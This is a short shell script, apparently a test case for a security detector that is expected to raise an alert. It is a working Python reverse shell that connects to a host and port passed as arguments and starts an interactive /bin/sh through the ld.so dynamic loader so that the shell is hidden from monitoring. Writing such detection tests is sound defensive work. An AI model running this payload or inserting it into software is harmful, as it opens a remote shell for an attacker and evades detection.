#!/bin/sh
# @file ld-so-loader.sh
# @brief Python puts the connection on its descriptors and runs the dynamic loader, which loads sh: the program that is executed is the loader and not a shell.
# @author Santiago Caicedo
#
# source: indirect execution through ld.so (ATT&CK T1218), applied to the python shell
# mode: reverse-tcp
# needs: python3
# expect: alert
# rule: R1
# severity: high

loader=/lib64/ld-linux-x86-64.so.2
[ -x "$loader" ] || exit 77
exec python3 -c 'import socket,os,sys;s=socket.socket();s.connect((sys.argv[1],int(sys.argv[2])));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];os.execl(sys.argv[3],sys.argv[3],"/bin/sh","-i")' "$1" "$2" "$loader"
